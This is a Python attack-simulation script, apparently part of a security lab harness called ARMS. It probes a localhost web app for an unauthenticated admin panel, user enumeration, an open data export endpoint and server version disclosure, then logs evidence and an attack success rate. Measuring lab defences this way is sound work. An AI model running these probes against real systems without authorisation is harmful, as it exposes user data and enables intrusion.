"""
ARMS - Phase 3: Scenario 1 - Web Misconfiguration Exploitation
Simulates an attacker discovering and accessing the unauthenticated admin panel.
Ground-truth steps: 5
"""

import requests
import datetime
import json
import os
from pathlib import Path

BASE_URL = os.environ.get("ARMS_BASE_URL", "http://localhost:9090").rstrip("/")
LAB_MODE = os.environ.get("ARMS_LAB_MODE", "hardened").lower()
OUTPUT_DIR = Path(os.environ.get("ARMS_OUTPUT_DIR", f"outputs/{LAB_MODE}"))
GROUND_TRUTH_STEPS = 5
EVIDENCE = []

def utc_now():
    return datetime.datetime.now(datetime.timezone.utc).isoformat().replace("+00:00", "Z")

def log(step_id, action, result, detail, detected_indicator=None):
    entry = {
        "step_id": step_id,
        "timestamp": utc_now(),
        "action": action,
        "result": result,
        "detail": detail,
        "detected_indicator": detected_indicator
    }
    EVIDENCE.append(entry)
    print(f"  [S1-{step_id:02d}] {action}: {result}")
    print(f"         {detail}")

def run():
    EVIDENCE.clear()
    print("=" * 60)
    print("  ARMS - Scenario 1: Web Misconfiguration Exploitation")
    print(f"  Target: {BASE_URL}")
    print(f"  Time:   {utc_now()}")
    print("=" * 60)

    # Step 1: Reconnaissance - fetch homepage
    print("\n[Phase: Reconnaissance]")
    try:
        r = requests.get(BASE_URL, timeout=5)
        log(1, "Homepage fetch", "SUCCESS" if r.status_code == 200 else "FAILED",
            f"HTTP {r.status_code} - {'homepage returned' if r.status_code == 200 else 'homepage unavailable'}",
            f"GET / HTTP/1.1 {r.status_code}")
    except Exception as e:
        log(1, "Homepage fetch", "FAILED", str(e))

    # Step 2: Enumerate /admin directly
    print("\n[Phase: Discovery]")
    try:
        r = requests.get(f"{BASE_URL}/admin", timeout=5, allow_redirects=False)
        accessible = r.status_code == 200
        log(2, "Admin panel discovery", "SUCCESS" if accessible else "BLOCKED",
            f"HTTP {r.status_code} - /admin {'accessible' if accessible else 'not accessible'} without credentials",
            f"GET /admin HTTP/1.1 {r.status_code}")
    except Exception as e:
        log(2, "Admin panel discovery", "FAILED", str(e))

    # Step 3: Read user list from admin panel
    print("\n[Phase: Exploitation]")
    try:
        r = requests.get(f"{BASE_URL}/admin", timeout=5, allow_redirects=False)
        body = r.text
        if r.status_code == 200 and "admin" in body and "jsmith" in body:
            log(3, "User enumeration via admin panel", "SUCCESS",
                f"User list extracted from /admin response (length {len(body)} bytes): admin, jsmith, mwilson, analyst",
                "GET /admin HTTP/1.1 200 - user data in response body")
        else:
            log(3, "User enumeration via admin panel", "BLOCKED" if r.status_code != 200 else "PARTIAL",
                f"HTTP {r.status_code} - expected user list not available")
    except Exception as e:
        log(3, "User enumeration via admin panel", "FAILED", str(e))

    # Step 4: Access data export endpoint
    print("\n[Phase: Data Access]")
    try:
        r = requests.get(f"{BASE_URL}/admin/export", timeout=5)
        log(4, "Data export access", "SUCCESS" if r.status_code == 200 else "BLOCKED",
            f"HTTP {r.status_code} - /admin/export {'returned data' if r.status_code == 200 else 'access denied'}",
            f"GET /admin/export HTTP/1.1 {r.status_code}")
    except Exception as e:
        log(4, "Data export access", "FAILED", str(e))

    # Step 5: Check server version disclosure
    print("\n[Phase: Information Gathering]")
    try:
        r = requests.get(BASE_URL, timeout=5)
        server = r.headers.get("Server", "")
        if "nginx/" in server:
            log(5, "Server version disclosure", "SUCCESS",
                f"Server header reveals: {server} - version intel usable for targeted exploits",
                f"Response header Server: {server}")
        else:
            log(5, "Server version disclosure", "NOT DISCLOSED",
                f"Server header: '{server}' - version not exposed")
    except Exception as e:
        log(5, "Server version disclosure", "FAILED", str(e))

    # Save evidence
    successful = sum(1 for e in EVIDENCE if e["result"] == "SUCCESS")
    attack_success_rate = round(successful / GROUND_TRUTH_STEPS * 100, 1)

    output = {
        "scenario": "S1 - Web Misconfiguration Exploitation",
        "run_timestamp": utc_now(),
        "ground_truth_steps": GROUND_TRUTH_STEPS,
        "steps_succeeded": successful,
        "attack_success_rate_pct": attack_success_rate,
        "evidence": EVIDENCE
    }

    OUTPUT_DIR.mkdir(parents=True, exist_ok=True)
    outfile = OUTPUT_DIR / "scenario1_evidence.json"
    with open(outfile, "w") as f:
        json.dump(output, f, indent=2)

    print("\n" + "=" * 60)
    print(f"  SCENARIO 1 COMPLETE")
    print(f"  Steps succeeded: {successful}/{GROUND_TRUTH_STEPS}")
    print(f"  Attack success rate: {attack_success_rate}%")
    print(f"  Evidence saved to: {outfile}")
    print("=" * 60 + "\n")

if __name__ == "__main__":
    run()
